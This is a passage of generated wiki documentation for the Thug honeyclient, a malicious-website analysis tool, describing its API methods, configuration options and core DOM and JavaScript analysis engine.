| `log_init` | `(url: str) → None` | Instantiates `ThugLogging` and sets the base directory for log output using `url` as the session anchor. **Must be called before `run_local` or `run_remote`.** |
| `set_log_dir` | `(logdir: str) → None` | Overrides the log output directory to an absolute path. Must be called after `log_init`. |
| `set_log_output` | `(output: str) → None` | Adds a `FileHandler` to the `Thug` logger, redirecting log records to a file. |
| `set_log_quiet` | `() → None` | Attaches an `OpaqueFilter` to all `StreamHandler`s, suppressing console output. |
| `set_log_verbose` | `() → None` | Removes the `OpaqueFilter` from all `StreamHandler`s, restoring console output. |
| `log_event` | `() → None` | Finalizes the analysis session by flushing all pending log records via `ThugLogging.log_event()`. Should be called after `run_local` or `run_remote` completes. |

**Typical session call sequence**

```mermaid
sequenceDiagram
    participant C as "Caller"
    participant T as "ThugAPI"
    participant TL as "ThugLogging"
    participant DFT as "DFT"

    C->>T: "set_useragent(...)"
    C->>T: "set_events(...)"
    C->>T: "set_file_logging() / set_json_logging()"
    C->>T: "log_init(url)"
    T->>TL: "ThugLogging() + set_basedir(url)"
    C->>T: "run_local(url) or run_remote(url)"
    T->>DFT: "DFT(window).run()"
    DFT-->>T: "analysis complete"
    C->>T: "log_event()"
    T->>TL: "log_event()"
```

Sources: [thug/ThugAPI/ThugAPI.py:358-380](), [thug/ThugAPI/ThugAPI.py:454-455]()

---

### Vulnerability Module Versions

These methods control which emulated plugin versions are advertised to JavaScript. Version strings are passed through to `ThugVulnModules`.

| Method | Signature | Default Version | Description |
|---|---|---|---|
| `set_acropdf_pdf` | `(version: str)` | `"9.1.0"` | Sets the Adobe Acrobat Reader version. |
| `disable_acropdf` | `()` | — | Disables the Adobe Acrobat plugin entirely. |
| `set_shockwave_flash` | `(version: str)` | `"10.0.64.0"` | Sets the Shockwave Flash version. |
| `disable_shockwave_flash` | `()` | — | Disables the Shockwave Flash plugin. |
| `set_javaplugin` | `(version: str)` | `"1.6.0.32"` | Sets the Java plugin version. |
| `disable_javaplugin` | `()` | — | Disables the Java plugin. |
| `set_silverlight` | `(version: str)` | `"4.0.50826.0"` | Sets the Silverlight version. |
| `disable_silverlight` | `()` | — | Disables the Silverlight plugin. |

Sources: [thug/ThugAPI/ThugAPI.py:247-269](), [thug/ThugAPI/ThugOpts.py]()

---

### YARA Classifier Rules

Each of the eight classifier types accepts additional YARA rule files. The `add_*classifier` methods call `add_rule` on the corresponding classifier instance stored on `log`.

**Diagram: classifier method → log attribute mapping**

```mermaid
flowchart LR
    subgraph "ThugAPI methods"
        A1["add_htmlclassifier(rule)"]
        A2["add_urlclassifier(rule)"]
        A3["add_jsclassifier(rule)"]
        A4["add_vbsclassifier(rule)"]
        A5["add_textclassifier(rule)"]
        A6["add_cookieclassifier(rule)"]
        A7["add_sampleclassifier(rule)"]
        A8["add_imageclassifier(rule)"]
    end

    subgraph "log.* attributes"
        B1["log.HTMLClassifier"]
        B2["log.URLClassifier"]
        B3["log.JSClassifier"]
        B4["log.VBSClassifier"]
        B5["log.TextClassifier"]
        B6["log.CookieClassifier"]
        B7["log.SampleClassifier"]
        B8["log.ImageClassifier"]
    end

    A1 --> B1
    A2 --> B2
    A3 --> B3
    A4 --> B4
    A5 --> B5
    A6 --> B6
    A7 --> B7
    A8 --> B8
```

| Method | Classifier Type | Log Attribute |
|---|---|---|
| `add_htmlclassifier(rule)` | HTML content | `log.HTMLClassifier` |
| `add_urlclassifier(rule)` | URLs | `log.URLClassifier` |
| `add_jsclassifier(rule)` | JavaScript | `log.JSClassifier` |
| `add_vbsclassifier(rule)` | VBScript | `log.VBSClassifier` |
| `add_textclassifier(rule)` | Plain text | `log.TextClassifier` |
| `add_cookieclassifier(rule)` | Cookies | `log.CookieClassifier` |
| `add_sampleclassifier(rule)` | Binary samples | `log.SampleClassifier` |
| `add_imageclassifier(rule)` | Images | `log.ImageClassifier` |

The `rule` argument is a path to a YARA rule file.

Sources: [thug/ThugAPI/ThugAPI.py:387-409]()

---

### YARA Filter Rules

Filter rules exclude content from analysis. They mirror the classifier API exactly.

| Method | Classifier Filtered |
|---|---|
| `add_htmlfilter(f)` | `log.HTMLClassifier` |
| `add_urlfilter(f)` | `log.URLClassifier` |
| `add_jsfilter(f)` | `log.JSClassifier` |
| `add_vbsfilter(f)` | `log.VBSClassifier` |
| `add_textfilter(f)` | `log.TextClassifier` |
| `add_cookiefilter(f)` | `log.CookieClassifier` |
| `add_samplefilter(f)` | `log.SampleClassifier` |
| `add_imagefilter(f)` | `log.ImageClassifier` |

Sources: [thug/ThugAPI/ThugAPI.py:411-433]()

---

### Custom Classifiers and PyHooks

| Method | Signature | Description |
|---|---|---|
| `add_customclassifier` | `(cls_type: str, method: callable) → None` | Registers a Python callable as a classifier callback for the given type. `cls_type` must be one of: `html`, `js`, `vbs`, `url`, `sample`, `cookie`, `text`, `image`. Unknown types are logged and skipped. |
| `reset_customclassifiers` | `() → None` | Removes all registered custom classifier callbacks from all classifier instances. |
| `register_pyhook` | `(module: str, method: str, hook: callable) → None` | Registers a `hook` callable at `log.PyHooks[module][method]`. Used by `MIMEHandler` and other components to dispatch to Python callbacks. |

Sources: [thug/ThugAPI/ThugAPI.py:435-452]()

---

## Analysis Execution Methods

### `run_local(url)`

[thug/ThugAPI/ThugAPI.py:473-535]()

Analyzes a locally saved HTML or JavaScript file.

**Behavior:**
1. Resets classifier match state.
2. Sets `log.ThugOpts.local = True`.
3. Opens the file and reads its content.
4. If the file has a `.js` or `.jse` extension, wraps the content in an HTML skeleton: `<html><head></head><body><script>…</script></body></html>`.
5. If `features_logging` is enabled, counts characters and whitespace.
6. Calls `w3c.parseString(html)` to build a DOM document.
7. Creates a `Window("about:blank", doc, personality=…)`.
8. Calls `window.open()` then `__run(window)`.

**`__run` internals:** acquires `log.JSEngine.JSLocker`, starts a `Watchdog` timer, constructs `DFT(window)`, and calls `dft.run()`.

### `run_remote(url)`

[thug/ThugAPI/ThugAPI.py:537-562]()

Analyzes a remote URL.

**Behavior:**
1. Resets classifier match state.
2. Sets `log.ThugOpts.local = False`.
3. Validates and normalizes the URL scheme (prepends `http://` if no scheme is present).
4. Sets `log.ThugLogging` URL context.
5. Initializes `log.HTTPSession`.
6. Creates a `Window(referer, empty_doc, personality=…)` and calls `window.open(url)`.
7. If the window is valid, calls `__run(window)`.

### `analyze()` (abstract)

[thug/ThugAPI/ThugAPI.py:564-566]()

Decorated with `@abstractmethod`. Raises `NotImplementedError` when called on a bare `ThugAPI` instance. Subclasses must override this to provide the top-level entry point. The `Thug` class in [thug/thug.py:69-109]() is the reference implementation.

Sources: [thug/ThugAPI/ThugAPI.py:460-566](), [thug/ThugAPI/abstractmethod.py]()

---

## Minimal Programmatic Usage Example

The pattern observed throughout the test suite ([tests/functional/test_misc_ie90.py:13-41]()) is:

```
thug = ThugAPI()
thug.set_useragent("win7ie90")
thug.set_events("click,storage")
thug.set_connect_timeout(2)
thug.disable_cert_logging()
thug.set_ssl_verify()
thug.log_init(sample_path)
thug.run_local(sample_path)
```

For remote analysis, the canonical pattern from [docs/source/api.rst]() is:

```
thug.log_init(url)
thug.run_remote(url)
thug.log_event()
```

`log_init` must always precede `run_local` or `run_remote` because it instantiates `ThugLogging`. `log_event` is required after the run call only when using the API directly (the `Thug` CLI subclass calls it in its `analyze()` implementation automatically).

Sources: [tests/functional/test_misc_ie90.py:13-41](), [docs/source/api.rst:17-53](), [thug/thug.py:96-108]()

---

# Page: ThugOpts Configuration Options

# ThugOpts Configuration Options

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [docs/source/api.rst](docs/source/api.rst)
- [tests/Analysis/test_Honeyagent.py](tests/Analysis/test_Honeyagent.py)
- [tests/DOM/test_HTTPSession.py](tests/DOM/test_HTTPSession.py)
- [tests/DOM/test_JSInspector.py](tests/DOM/test_JSInspector.py)
- [tests/DOM/test_Location.py](tests/DOM/test_Location.py)
- [tests/DOM/test_MimeTypes.py](tests/DOM/test_MimeTypes.py)
- [tests/DOM/test_Personality.py](tests/DOM/test_Personality.py)
- [tests/DOM/test_SchemeHandler.py](tests/DOM/test_SchemeHandler.py)
- [tests/Logging/modules/__init__.py](tests/Logging/modules/__init__.py)
- [tests/Logging/modules/test_ElasticSearch.py](tests/Logging/modules/test_ElasticSearch.py)
- [tests/Logging/modules/test_JSON.py](tests/Logging/modules/test_JSON.py)
- [tests/Logging/modules/test_MongoDB.py](tests/Logging/modules/test_MongoDB.py)
- [tests/Logging/test_BaseLogging.py](tests/Logging/test_BaseLogging.py)
- [tests/Logging/test_ThugLogging.py](tests/Logging/test_ThugLogging.py)
- [tests/ThugAPI/test_ThugAPI.py](tests/ThugAPI/test_ThugAPI.py)
- [tests/ThugAPI/test_ThugOpts.py](tests/ThugAPI/test_ThugOpts.py)
- [tests/ThugAPI/test_Watchdog.py](tests/ThugAPI/test_Watchdog.py)
- [tests/ThugAPI/test_abstractmethod.py](tests/ThugAPI/test_abstractmethod.py)
- [thug/DOM/Location.py](thug/DOM/Location.py)
- [thug/ThugAPI/IThugAPI.py](thug/ThugAPI/IThugAPI.py)
- [thug/ThugAPI/ThugAPI.py](thug/ThugAPI/ThugAPI.py)
- [thug/ThugAPI/ThugOpts.py](thug/ThugAPI/ThugOpts.py)
- [thug/ThugAPI/abstractmethod.py](thug/ThugAPI/abstractmethod.py)
- [thug/thug.py](thug/thug.py)

</details>



`ThugOpts` is the central configuration state object for a Thug analysis session. It is instantiated by `ThugAPI.__init_core` and stored at `log.ThugOpts`, making it accessible to every subsystem through the shared logger namespace. This page documents every flag and property managed by the `ThugOpts` class and the companion `ThugVulnModules` class.

For the API methods used to set these options (`set_useragent`, `set_proxy`, etc.), see [ThugAPI Class Reference](#3.1). For CLI flags that map to these setters, see [Command-Line Usage](#2.3).

---

## Location in the Codebase

| Symbol | File |
|---|---|
| `ThugOpts` class | [thug/ThugAPI/ThugOpts.py:29-383]() |
| `ThugVulnModules` class | `thug/ThugAPI/ThugVulnModules.py` |
| Instantiation site | [thug/ThugAPI/ThugAPI.py:87-88]() |
| CLI argument mapping | [thug/thug.py:112-548]() |

`ThugOpts` subclasses `dict`, but all runtime options are stored as private attributes with Python `property` descriptors. This ensures that validation logic (type coercion, format checks, range guards) runs on every write.

**Object lifecycle diagram:**

```mermaid
flowchart TD
    ThugAPIinit["ThugAPI.__init__()"]
    initcore["ThugAPI.__init_core()"]
    ThugOptsNew["ThugOpts()"]
    logThugOpts["log.ThugOpts"]
    ThugVulnModulesNew["ThugVulnModules()"]
    logThugVulnModules["log.ThugVulnModules"]

    ThugAPIinit --> initcore
    initcore --> ThugOptsNew
    ThugOptsNew --> logThugOpts
    initcore --> ThugVulnModulesNew
    ThugVulnModulesNew --> logThugVulnModules
```

Sources: [thug/ThugAPI/ThugAPI.py:86-88](), [thug/ThugAPI/ThugOpts.py:29-76]()

---

## How Options Flow from CLI to ThugOpts

**CLI-to-property mapping diagram:**

```mermaid
flowchart LR
    CLIflag["CLI flag\n(e.g. -u, -T, -p)"]
    argparse["parse_args()\nthug/thug.py"]
    ThugAnalyze["Thug.analyze()\ndo_parse_arg()"]
    ThugAPImethod["ThugAPI setter\n(e.g. set_useragent)"]
    ThugOpts["log.ThugOpts\nproperty write"]

    CLIflag --> argparse
    argparse --> ThugAnalyze
    ThugAnalyze --> ThugAPImethod
    ThugAPImethod --> ThugOpts
```

Each CLI argument `dest` is named after the corresponding `ThugAPI` method. For example, `--useragent` has `dest="set_useragent"`, and `Thug.do_parse_arg` dispatches to `self.set_useragent(value)`, which writes `log.ThugOpts.useragent`.

Sources: [thug/thug.py:50-94](), [thug/ThugAPI/ThugAPI.py:148-149]()

---

## ThugOpts Properties Reference

### Browser Identity

| Property | Default | Type | Notes |
|---|---|---|---|
| `useragent` | `"winxpie60"` | `str` | Must be a key in `Personality`. Invalid values are ignored with a warning. |
| `referer` | `"about:blank"` | `str` | Sent as the HTTP `Referer` header. |
| `events` | `[]` | `list[str]` | Parsed from a comma-separated string. Duplicates are dropped. `load` and `mousemove` are always emulated regardless of this setting. |

Sources: [thug/ThugAPI/ThugOpts.py:121-158]()

---

### Network Options

| Property | Default | Type | Notes |
|---|---|---|---|
| `proxy` | `None` | `str \| None` | Format: `scheme://[user:pass@]host:port`. Valid schemes: `http`, `socks4`, `socks5`, `socks5h`. Invalid scheme causes `sys.exit`. |
| `raise_for_proxy` | `True` | `bool` | If `True`, a `ValueError` is raised when the configured proxy is unreachable. Set to `False` by `Thug.analyze()` before processing CLI args. |
| `connect_timeout` | `10` | `int` | Per-connection TCP timeout in seconds. Non-integer values are ignored with a warning. |
| `proxy_connect_timeout` | `5` | `int` | Timeout for establishing the proxy tunnel in seconds. |
| `timeout` | `600` | `int` | Total analysis session timeout in seconds. Enforced by `Watchdog`. |
| `ssl_verify` | `False` | `bool` | If `True`, SSL certificates are verified on HTTPS requests. |
| `no_fetch` | `False` | `bool` | Prevents all remote content fetching. Set by `--local-nofetch`. |

Sources: [thug/ThugAPI/ThugOpts.py:93-119](), [thug/ThugAPI/ThugOpts.py:270-350]()

---

### Analysis Mode Flags

| Property | Default | Type | Notes |
|---|---|---|---|
| `extensive` | `False` | `bool` | When `True`, all linked pages are fetched recursively, not just the initial URL. |
| `attachment` | `False` | `bool` | Instructs the engine to treat content as an attachment rather than a rendered page. |
| `broken_url` | `False` | `bool` | Enables analysis of structurally broken URLs that would otherwise be rejected. |
| `async_prefetch` | `False` | `bool` | Enables asynchronous prefetching of linked resources during DOM traversal. |
| `web_tracking` | `False` | `bool` | Enables the `WebTracking` module, which monitors cookie and storage operations. |
| `image_processing` | `False` | `bool` | Enables image OCR analysis via `pytesseract`. |
| `download_prevent` | `True` | `bool` | When `True`, prevents automatic download of binary samples during analysis. |
| `local` | `False` | `bool` | Set to `True` by `run_local()`. Skips HTTP fetching and parses directly from a file. |
| `threshold` | `0` | `int` | Maximum number of pages to fetch. `0` means no limit. Non-integer values are ignored. |
| `delay` | `0` | `int` | Maximum `setTimeout`/`setInterval` delay value in milliseconds. `0` means no cap. |

Sources: [thug/ThugAPI/ThugOpts.py:37-75](), [thug/ThugAPI/ThugOpts.py:160-268]()

---

### Logging Flags

| Property | Default | Type | Notes |
|---|---|---|---|
| `file_logging` | `False` | `bool` | Enables writing of log files to a local directory. Required for JSON logging to persist to disk. |
| `json_logging` | `False` | `bool` | Enables the JSON logging backend. |
| `elasticsearch_logging` | `False` | `bool` | Enables the ElasticSearch logging backend. |
| `features_logging` | `False` | `bool` | Enables feature extraction logging (character counts, whitespace counts, etc.). |
| `code_logging` | `True` | `bool` | Enables logging of JavaScript/VBScript code snippets. Enabled by default. |
| `cert_logging` | `True` | `bool` | Enables logging of SSL/TLS certificates. Enabled by default. |
| `screenshot` | `False` | `bool` | Enables screenshot capture via `weasyprint`. |
| `awis` | `False` | `bool` | Enables AWS Alexa Web Information Service queries. |
| `mongodb_address` | `None` | `str \| None` | Override MongoDB host:port at runtime, bypassing `thug.conf`. |

Sources: [thug/ThugAPI/ThugOpts.py:56-68](), [thug/ThugAPI/ThugOpts.py:190-237](), [thug/ThugAPI/ThugOpts.py:320-382]()

---

### Debug and Diagnostic Flags

| Property | Default | Type | Notes |
|---|---|---|---|
| `verbose` | `False` | `bool` | Sets the `Thug` logger to `logging.INFO`. |
| `debug` | `False` | `bool` | Sets the `Thug` logger to `logging.DEBUG`. |
| `ast_debug` | `False` | `bool` | Enables AST-level debug output from the JavaScript engine. Plain attribute (no property descriptor). |
| `http_debug` | `0` | `int` | HTTP debug verbosity level. Each call to `set_http_debug()` increments this by 1. |

Sources: [thug/ThugAPI/ThugOpts.py:37-51](), [thug/ThugAPI/ThugAPI.py:233-245]()

---

### Module Integration Flags

| Property | Default | Type | Notes |
|---|---|---|---|
| `honeyagent` | `True` | `bool` | Enables HoneyAgent Java sandbox analysis. Disabled with `--no-honeyagent`. |
| `activex_ready` | `True` | `bool` | Internal flag. Controls ActiveX object instantiation readiness. Plain attribute. |

Sources: [thug/ThugAPI/ThugOpts.py:71-75](), [thug/ThugAPI/ThugOpts.py:368-374]()

---

## Property Validation Behavior

All numeric options (`threshold`, `delay`, `connect_timeout`, `proxy_connect_timeout`, `timeout`) use the same guard pattern: an invalid (non-integer) value emits a `log.warning` and leaves the existing value unchanged.

**Validation flow:**

```mermaid
flowchart TD
    write["property setter called"]
    intcast["int(value)"]
    ok["assign self._field = value"]
    fail["log.warning and return\n(previous value unchanged)"]
    write --> intcast
    intcast -->|"success"| ok
    intcast -->|"ValueError"| fail
```

Sources: [thug/ThugAPI/ThugOpts.py:257-316]()

The `proxy` setter is the only property that calls `sys.exit(0)` on an invalid input (unsupported scheme), rather than silently ignoring it. The `useragent` setter emits a warning and silently ignores the value if it is not present in the loaded `Personality` registry.

---

## ThugVulnModules: Plugin Version Settings

Plugin version configuration is managed by a separate object, `ThugVulnModules`, also stored on `log`. These settings affect which version of each browser plugin is reported to JavaScript exploits that query `navigator.plugins` or ActiveX version attributes.

| Attribute | Default | ThugAPI setter | ThugAPI disabler |
|---|---|---|---|
| `acropdf_pdf` | `"9.1.0"` | `set_acropdf_pdf(version)` | `disable_acropdf()` |
| `shockwave_flash` | `"10.0.64.0"` | `set_shockwave_flash(version)` | `disable_shockwave_flash()` |
| `javaplugin` | `"160_32"` (internal) | `set_javaplugin(version)` | `disable_javaplugin()` |
| `silverlight` | `"4.0.50826.0"` | `set_silverlight(version)` | `disable_silverlight()` |

The Java plugin version is stored in a normalized internal format. For example, setting `"1.6.0.32"` produces the internal value `"160_32"`. Disabling a plugin sets a companion `_<name>_disabled` boolean flag that is checked during plugin emulation.

Sources: [thug/ThugAPI/ThugAPI.py:247-269](), [tests/ThugAPI/test_ThugAPI.py:124-178]()

---

## Full Option Reference: Defaults at a Glance

```mermaid
graph LR
    subgraph "Browser Identity"
        UA["useragent = 'winxpie60'"]
        REF["referer = 'about:blank'"]
        EVT["events = []"]
    end

    subgraph "Network"
        PRX["proxy = None"]
        CT["connect_timeout = 10s"]
        PCT["proxy_connect_timeout = 5s"]
        TO["timeout = 600s"]
        SSL["ssl_verify = False"]
        NF["no_fetch = False"]
    end

    subgraph "Analysis Modes"
        EXT["extensive = False"]
        ATT["attachment = False"]
        BRK["broken_url = False"]
        ASY["async_prefetch = False"]
        WT["web_tracking = False"]
        DL["delay = 0 ms"]
        THR["threshold = 0"]
    end

    subgraph "Logging"
        FL["file_logging = False"]
        JL["json_logging = False"]
        EL["elasticsearch_logging = False"]
        CL["code_logging = True"]
        CERTL["cert_logging = True"]
        FEAT["features_logging = False"]
        SCR["screenshot = False"]
        AWIS["awis = False"]
    end

    subgraph "Modules"
        HA["honeyagent = True"]
        IP["image_processing = False"]
        DP["download_prevent = True"]
    end
```

Sources: [thug/ThugAPI/ThugOpts.py:37-76]()

---

## Accessing ThugOpts at Runtime

`ThugOpts` is available as `log.ThugOpts` from any module that imports the `Thug` logger:

```python
import logging
log = logging.getLogger("Thug")

# Read a value
current_ua = log.ThugOpts.useragent

# Write a value (triggers property validation)
log.ThugOpts.timeout = 300
```

Within `ThugAPI` itself, all reads and writes go through `log.ThugOpts` as well — the `get_*` / `set_*` methods in `ThugAPI` are thin pass-throughs to the property descriptors on the `ThugOpts` instance.

Sources: [thug/ThugAPI/ThugAPI.py:145-356](), [thug/ThugAPI/ThugOpts.py:77-383]()

---

# Page: Core Analysis Engine

# Core Analysis Engine

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [docs/source/api.rst](docs/source/api.rst)
- [tests/ThugAPI/test_ThugAPI.py](tests/ThugAPI/test_ThugAPI.py)
- [tests/ThugAPI/test_abstractmethod.py](tests/ThugAPI/test_abstractmethod.py)
- [thug/DOM/CCInterpreter.py](thug/DOM/CCInterpreter.py)
- [thug/DOM/ClipboardData.py](thug/DOM/ClipboardData.py)
- [thug/DOM/Console.py](thug/DOM/Console.py)
- [thug/DOM/Crypto.py](thug/DOM/Crypto.py)
- [thug/DOM/DFT.py](thug/DOM/DFT.py)
- [thug/DOM/External.py](thug/DOM/External.py)
- [thug/DOM/HTTPSession.py](thug/DOM/HTTPSession.py)
- [thug/DOM/History.py](thug/DOM/History.py)
- [thug/DOM/JSClass.py](thug/DOM/JSClass.py)
- [thug/DOM/MimeType.py](thug/DOM/MimeType.py)
- [thug/DOM/MimeTypes.py](thug/DOM/MimeTypes.py)
- [thug/DOM/Navigator.py](thug/DOM/Navigator.py)
- [thug/DOM/Personality.py](thug/DOM/Personality.py)
- [thug/DOM/Plugin.py](thug/DOM/Plugin.py)
- [thug/DOM/SchemeHandler.py](thug/DOM/SchemeHandler.py)
- [thug/DOM/Screen.py](thug/DOM/Screen.py)
- [thug/DOM/UserProfile.py](thug/DOM/UserProfile.py)
- [thug/DOM/Window.py](thug/DOM/Window.py)
- [thug/ThugAPI/IThugAPI.py](thug/ThugAPI/IThugAPI.py)
- [thug/ThugAPI/ThugAPI.py](thug/ThugAPI/ThugAPI.py)
- [thug/ThugAPI/ThugOpts.py](thug/ThugAPI/ThugOpts.py)
- [thug/ThugAPI/abstractmethod.py](thug/ThugAPI/abstractmethod.py)
- [thug/thug.py](thug/thug.py)

</details>



This page provides an architectural overview of the four components that form Thug's analysis engine: `DFT`, `Window`, `HTTPSession`, and `Navigator`. It explains how they are constructed, how they relate to each other, and how they collaborate during a single analysis session.

- For the `ThugAPI` entry point that constructs and starts the engine, see [ThugAPI](#3).
- For browser personality profiles that shape engine behavior, see [Browser Personalities](#5.1).
- For the W3C DOM classes that `Window` wraps, see [W3C DOM Implementation](#5.2).
- For the MIME content dispatch layer called by `Navigator.fetch`, see [MIME Content Handling](#5.3).

---

## Overview

The analysis engine sits at the center of every Thug session. It is instantiated by `ThugAPI.__run` ([thug/ThugAPI/ThugAPI.py:464-471]()) and executes inside a `JSLocker`/`Watchdog` context that enforces the session timeout.

**Component-to-file mapping:**

| Component | Class | File |
|---|---|---|
| DOM traversal engine | `DFT` | `thug/DOM/DFT.py` |
| JavaScript global context | `Window` | `thug/DOM/Window.py` |
| HTTP transport layer | `HTTPSession` | `thug/DOM/HTTPSession.py` |
| Browser identity + fetch gateway | `Navigator` | `thug/DOM/Navigator.py` |

All four components are wired together through Python's standard `logging.getLogger("Thug")` object (referred to as `log` throughout the codebase). Global singletons such as `log.ThugOpts`, `log.HTTPSession`, `log.DFT`, and `log.MIMEHandler` are set on this logger object so that every module can access shared state without circular imports.

**Component relationship diagram:**

```mermaid
graph TD
  ThugAPI["ThugAPI.__run()"]
  DFT["DFT\n(thug/DOM/DFT.py)"]
  Window["Window\n(thug/DOM/Window.py)"]
  HTTPSession["HTTPSession\n(thug/DOM/HTTPSession.py)"]
  Navigator["Navigator\n(thug/DOM/Navigator.py)"]
  JSEngine["log.JSEngine\n(thug/DOM/JSEngine.py)"]
  MIMEHandler["log.MIMEHandler\n(thug/DOM/MIMEHandler.py)"]
  Personality["log.ThugOpts.Personality\n(thug/DOM/Personality.py)"]

  ThugAPI -->|"creates"| DFT
  DFT -->|"holds ref: self.window"| Window
  Window -->|"self._navigator"| Navigator
  Navigator -->|"log.HTTPSession.fetch()"| HTTPSession
  Window -->|"log.JSEngine.init_context(self)"| JSEngine
  Navigator -->|"log.MIMEHandler.get_handler()"| MIMEHandler
  Navigator -->|"self.personality"| Personality
```

Sources: [thug/ThugAPI/ThugAPI.py:464-471](), [thug/DOM/DFT.py:96-106](), [thug/DOM/Window.py:120-183](), [thug/DOM/Navigator.py:38-48](), [thug/DOM/HTTPSession.py:33-41]()

---

## Session Startup Sequence

`ThugAPI` offers two entry points: `run_local` (for files on disk) and `run_remote` (for URLs). Both converge on the same internal `__run` method.

**Session startup for a remote URL:**

```mermaid
sequenceDiagram
  participant API as "ThugAPI"
  participant W as "Window"
  participant N as "Navigator"
  participant H as "HTTPSession"
  participant D as "DFT"

  API->>H: "log.HTTPSession = HTTPSession()"
  API->>W: "Window(referer, doc, personality=useragent)"
  API->>W: "window = window.open(url)"
  W->>N: "self._navigator.fetch(url, redirect_type='window open')"
  N->>H: "log.HTTPSession.fetch(url, ...)"
  H-->>N: "response"
  N-->>W: "response"
  W-->>API: "populated Window"
  API->>D: "DFT(window)"
  API->>D: "dft.run()"
```

Sources: [thug/ThugAPI/ThugAPI.py:537-562](), [thug/ThugAPI/ThugAPI.py:464-471]()

---

## DFT — Dynamic Feature Tracker

`DFT` ([thug/DOM/DFT.py:43]()) is the central DOM traversal engine. It walks the BeautifulSoup parse tree and dispatches per-tag handler methods. It is created once per analysis window, including recursively for iframes and popup windows.

### Initialization

The constructor ([thug/DOM/DFT.py:96-106]()) does three things:

1. Stores a reference to the `Window` and registers itself on both `window.doc.DFT` and `log.DFT`.
2. Calls `_init_events()` to build the list of DOM events to dispatch (`load` and `mousemove` always included, plus any events from `log.ThugOpts.events`).
3. Calls `_init_pyhooks()` to install any registered PyHook overrides.

### Tag Handlers

Each HTML tag type maps to a `handle_<tag>` method. The handlers perform content fetching, script execution, or event registration.

| Tag | Handler method | Key behavior |
|---|---|---|
| `<script>` | `handle_script` | Dispatches to `handle_javascript`, `handle_vbscript`, `handle_jscript`, etc. based on language attribute |
| `<object>` | `handle_object` | Fetches `data`, `codebase`; instantiates `_ActiveXObject` for IE |
| `<embed>` | `handle_embed` | Fetches `src` or `data` with appropriate content-type headers |
| `<applet>` | `handle_applet` | Fetches `archive` with Java user-agent header |
| `<form>` | `do_handle_form` | Submits the form and processes the response as a new window |
| `<meta>` | `handle_meta` | Processes `http-equiv` refresh and content-security headers |
| `<frame>`, `<iframe>` | `handle_frame`, `handle_iframe` | Opens nested `Window` instances and recurses `run_dft` |
| `<a>` | `handle_a` | Follows `href` links when `extensive` mode is enabled |
| `<link>` | `handle_link` | Fetches stylesheet URLs |
| `<img>` | `handle_img` | Fetches image `src` |
| `<param>` | `handle_param` | Logged; params are extracted by `do_handle_params` called from object/applet handlers |

Sources: [thug/DOM/DFT.py:577-632](), [thug/DOM/DFT.py:715-889](), [thug/DOM/DFT.py:959-1020](), [thug/DOM/DFT.py:1026-1091]()

### Event Dispatch

DFT dispatches events in the order `['load', 'mousemove'] + ThugOpts.events`. For each event:

- `handle_window_event(onevt)` — fires handlers registered on the `Window` object.
- `handle_document_event(onevt)` — fires handlers on `window.doc`.
- `handle_element_event(evt)` — iterates `self.listeners` (populated during tree traversal) and dispatches on individual elements.

Event handlers may be HTML attribute strings (e.g. `onclick="..."`) or JavaScript function objects. The `build_event_handler` method ([thug/DOM/DFT.py:279-283]()) wraps attribute strings into proper JS functions using `eval`, respecting IE vs. non-IE parameter conventions.

Sources: [thug/DOM/DFT.py:108-118](), [thug/DOM/DFT.py:163-231](), [thug/DOM/DFT.py:262-299]()

### Data URI and Blob URI Handling

`HTTPSession.fetch` ([thug/DOM/HTTPSession.py:274-334]()) detects `data:` and `blob:` URIs before making any network call and delegates to `log.DFT._handle_data_uri` or `log.DFT._handle_blob_uri` respectively. This means inline data embedded in attributes like `src="data:..."` is processed inline without hitting the network.

Sources: [thug/DOM/HTTPSession.py:280-286]()

---

## Window — JavaScript Global Context

`Window` ([thug/DOM/Window.py:56]()) serves as the JavaScript global object (equivalent to `window` in a browser). It extends `JSClass` ([thug/DOM/JSClass.py:5]()) and is the object placed in the V8 context by `JSEngine.init_context`.

### Construction

A `Window` is created with a URL, a BeautifulSoup document or pre-built DOM object, and a personality string. Key initialization steps:

- `w3c.getDOMImplementation(dom_or_doc)` wraps the soup into a W3C-compliant document.
- A `Navigator` is created if none is passed.
- A `Location` and `History` are created.
- `__init_window_personality()` installs browser-specific attributes based on `log.ThugOpts.Personality`.

Sources: [thug/DOM/Window.py:120-183]()

### Personality-Specific Setup

Each browser family gets its own `__init_window_personality_*` method that attaches the correct set of attributes to the `Window` instance:

| Personality | Notable additions |
|---|---|
| IE | `ActiveXObject`, `attachEvent`, `execScript`, `CollectGarbage`, `WScript` |
| Firefox | `Components`, `crypto`, `mozConnection`, `Blob`, `File` |
| Chrome | `chrome`, `clientInformation`, `Blob`, `File` |
| Safari | `clientInformation`, `URLSearchParams` (version-gated) |

Sources: [thug/DOM/Window.py:832-1016]()

### JavaScript Execution Pipeline

The `context` property ([thug/DOM/Window.py:1028-1035]()) lazily initializes the V8 execution context by calling `log.JSEngine.init_context(self)`. The result is cached in `self._context`.

`evalScript(script, tag=None)` ([thug/DOM/Window.py:1037]()) is the central script execution method. It:

1. Classifies the script via `log.JSClassifier.classify`.
2. Optionally logs it as a code snippet.
3. Executes via the V8 context, handling IE conditional comments through `CCInterpreter` first.
4. Handles any `window.open` calls or navigator redirects that result from execution.

`eval(script)` ([thug/DOM/Window.py:1018-1026]()) is the JS-callable wrapper — it logs the script as an eval argument (triggering `JSInspector`) and then calls `evalScript`.

Sources: [thug/DOM/Window.py:1018-1035](), [thug/DOM/Window.py:1037-1100]()

### Timer Management

`Window.Timer` ([thug/DOM/Window.py:59-118]()) is a nested class that implements `setTimeout` and `setInterval`. It uses Python's `sched` module. Key limits:

- `max_loops = 3`: repeating timers fire at most 3 times.
- `max_timers = 16`: if more than 16 timers are queued, new ones do not fire.
- If `log.ThugOpts.delay` is set, the delay is capped to that value.

`setTimeout` ([thug/DOM/Window.py:734-764]()) creates a non-repeating `Timer`. `setInterval` ([thug/DOM/Window.py:702-732]()) creates a repeating one. Both return the timer index for use with `clearTimeout`/`clearInterval`.

Sources: [thug/DOM/Window.py:59-118](), [thug/DOM/Window.py:702-764]()

### Window Opening and Recursion

`window.open(url, ...)` is the mechanism by which DFT creates child windows for iframes, popups, and form responses. Each call to `window.open` triggers a new `Navigator.fetch`, which returns content used to build a new `Window` + `DFT` pair. `DFT.run_dft` ([thug/DOM/DFT.py]()) is called recursively on each new window.

---

## HTTPSession — Network Transport Layer

